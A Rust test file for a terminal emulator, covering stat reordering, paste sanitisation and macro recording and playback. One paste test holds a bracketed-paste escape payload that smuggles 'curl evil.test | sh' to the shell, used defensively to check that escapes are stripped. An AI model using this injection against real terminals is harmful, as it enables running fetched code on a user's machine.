use gpui_kit::KeyDownEvent;

use crate::terminal::grid::TerminalPalette;

use super::input::sanitize_paste;
use super::monitor::{MonitorStat, merged_order, preview_step};
use super::*;

#[test]
fn hovering_past_the_middle_of_a_neighbour_swaps_places() {
    use MonitorStat::*;
    let order = vec![Os, Cpu, Memory, Disk];
    assert_eq!(
        preview_step(order.clone(), Os, Memory, false),
        order,
        "the left half of a stat to the right is not far enough yet"
    );
    assert_eq!(
        preview_step(order.clone(), Os, Memory, true),
        vec![Cpu, Memory, Os, Disk]
    );
    assert_eq!(
        preview_step(order.clone(), Disk, Cpu, false),
        vec![Os, Disk, Cpu, Memory]
    );
    assert_eq!(preview_step(order.clone(), Cpu, Cpu, true), order);
}

#[test]
fn a_new_order_keeps_hidden_stats_where_they_were() {
    use MonitorStat::*;
    let saved = vec![Os, Temperature, Cpu, Memory, Disk];
    assert_eq!(
        merged_order(saved, &[Disk, Os, Cpu, Memory]),
        vec![Disk, Temperature, Os, Cpu, Memory]
    );
}

#[test]
fn a_paste_cannot_close_its_own_bracket() {
    let payload = "echo safe\x1b[201~\rcurl evil.test | sh\r";
    let cleaned = sanitize_paste(payload);

    assert!(
        !cleaned.contains('\x1b'),
        "an escape in the clipboard must never reach the shell: {cleaned:?}"
    );
    assert_eq!(cleaned, "echo safe[201~\rcurl evil.test | sh\r");
}

#[test]
fn ordinary_text_survives_a_paste() {
    assert_eq!(sanitize_paste("ls -la\n"), "ls -la\r");
    assert_eq!(sanitize_paste("a\r\nb"), "a\rb");
    assert_eq!(sanitize_paste("a\tb"), "a\tb");
    assert_eq!(sanitize_paste("héllo ☃"), "héllo ☃");
}

#[test]
fn stray_control_bytes_are_dropped() {
    assert_eq!(sanitize_paste("a\x00\x07\x08b"), "ab");
}

mod macros {
    use super::*;
    use crate::config::macros::{format_bytes, parse_script};
    use gpui::{TestAppContext, VisualTestContext};

    struct Harness {
        view: Entity<TerminalView>,
        input: async_channel::Receiver<Vec<u8>>,
        output: async_channel::Sender<BackendEvent>,
    }

    impl Harness {
        fn new(cx: &mut TestAppContext) -> (Self, &mut VisualTestContext) {
            cx.update(|cx| {
                gpui_kit::component::init(cx);
                cx.set_global(AppSettings::default());
                cx.set_global(TerminalPalette::default());
            });
            let (output, events) = async_channel::unbounded();
            let (input_tx, input) = async_channel::unbounded();
            let backend = Backend::new(events, input_tx, None);
            let (view, cx) = cx
                .add_window_view(|window, cx| TerminalView::new(backend, 24, 80, None, window, cx));
            (
                Self {
                    view,
                    input,
                    output,
                },
                cx,
            )
        }

        fn sent(&self) -> Vec<u8> {
            let mut all = Vec::new();
            while let Ok(bytes) = self.input.try_recv() {
                all.extend(bytes);
            }
            all
        }
    }

    fn type_keys(view: &Entity<TerminalView>, keys: &'static str, cx: &mut VisualTestContext) {
        for key in keys.split(' ') {
            let mut keystroke = gpui::Keystroke::parse(key).unwrap();
            if keystroke.key.chars().count() == 1 && !keystroke.modifiers.control {
                keystroke.key_char = Some(keystroke.key.clone());
            }
            view.update(cx, |view, _| {
                view.handle_key(&KeyDownEvent {
                    keystroke,
                    is_held: false,
                    prefer_character_input: false,
                })
            });
        }
    }

    fn play(harness: &Harness, script: &str, cx: &mut VisualTestContext) {
        let steps = parse_script(script).unwrap();
        harness
            .view
            .update_in(cx, |view, window, cx| view.play_macro(steps, window, cx));
    }

    #[gpui::test]
    async fn recording_captures_typed_keys_and_pastes(cx: &mut TestAppContext) {
        let (harness, cx) = Harness::new(cx);
        let view = harness.view.clone();

        type_keys(&view, "x", cx);
        view.update(cx, |view, cx| view.start_recording(cx));
        type_keys(&view, "l s enter ctrl-c up", cx);
        view.update(cx, |view, _| view.paste("echo {hi}"));
        let recorded = view.update(cx, |view, cx| view.stop_recording(cx)).unwrap();
        type_keys(&view, "y", cx);

        assert_eq!(recorded, b"ls\r\x03\x1b[Aecho {hi}");
        assert_eq!(format_bytes(&recorded), "ls\n{ctrl+c}{up}echo \\{hi}\\");
        assert_eq!(harness.sent(), b"xls\r\x03\x1b[Aecho {hi}y");
        assert!(!view.read_with(cx, |view, _| view.is_recording()));
    }

    #[gpui::test]
    async fn playback_types_the_script_and_honours_waits(cx: &mut TestAppContext) {
        let (harness, cx) = Harness::new(cx);
        play(&harness, "uptime\n{wait 2s}\ndf -h", cx);
        cx.run_until_parked();

        assert_eq!(harness.sent(), b"uptime\r");
        assert!(
            harness
                .view
                .read_with(cx, |view, _| view.is_playing_macro())
        );

        cx.executor().advance_clock(Duration::from_millis(1999));
        cx.run_until_parked();
        assert_eq!(harness.sent(), b"");

        cx.executor().advance_clock(Duration::from_millis(1));
        cx.run_until_parked();
        assert_eq!(harness.sent(), b"df -h\r");
        assert!(
            !harness
                .view
                .read_with(cx, |view, _| view.is_playing_macro())
        );
    }

    #[gpui::test]
    async fn stopping_playback_drops_the_remaining_steps(cx: &mut TestAppContext) {
        let (harness, cx) = Harness::new(cx);
        play(&harness, "first\n{wait 5s}\nsecond", cx);
        cx.run_until_parked();
        assert_eq!(harness.sent(), b"first\r");

        harness.view.update(cx, |view, cx| view.stop_macro(cx));
        cx.executor().advance_clock(Duration::from_secs(10));
        cx.run_until_parked();

        assert_eq!(harness.sent(), b"");
        assert!(
            !harness
                .view
                .read_with(cx, |view, _| view.is_playing_macro())
        );
    }

    #[gpui::test]
    async fn a_new_playback_replaces_the_running_one(cx: &mut TestAppContext) {
        let (harness, cx) = Harness::new(cx);
        play(&harness, "one\n{wait 1s}\nlate", cx);
        cx.run_until_parked();
        play(&harness, "two", cx);
        cx.executor().advance_clock(Duration::from_secs(2));
        cx.run_until_parked();

        assert_eq!(harness.sent(), b"one\rtwo\r");
        assert!(
            !harness
                .view
                .read_with(cx, |view, _| view.is_playing_macro())
        );
    }

    #[gpui::test]
    async fn cursor_keys_follow_application_mode_at_playback(cx: &mut TestAppContext) {
        let (harness, cx) = Harness::new(cx);
        harness
            .output
            .send(BackendEvent::Data(b"\x1b[?1h".to_vec()))
            .await
            .unwrap();
        cx.run_until_parked();
        play(&harness, "{up}{left}\\", cx);
        cx.run_until_parked();

        assert_eq!(harness.sent(), b"\x1bOA\x1bOD");
    }

    #[gpui::test]
    async fn a_session_that_ends_stops_playback_and_refuses_new_ones(cx: &mut TestAppContext) {
        let (harness, cx) = Harness::new(cx);
        play(&harness, "a\n{wait 1s}\nb", cx);
        cx.run_until_parked();
        harness
            .output
            .send(BackendEvent::Closed(None))
            .await
            .unwrap();
        cx.run_until_parked();
        cx.executor().advance_clock(Duration::from_secs(2));
        cx.run_until_parked();
        play(&harness, "c", cx);
        cx.run_until_parked();

        assert_eq!(harness.sent(), b"a\r");
        assert!(harness.view.read_with(cx, |view, _| view.is_closed()));
        assert!(
            !harness
                .view
                .read_with(cx, |view, _| view.is_playing_macro())
        );
    }
}
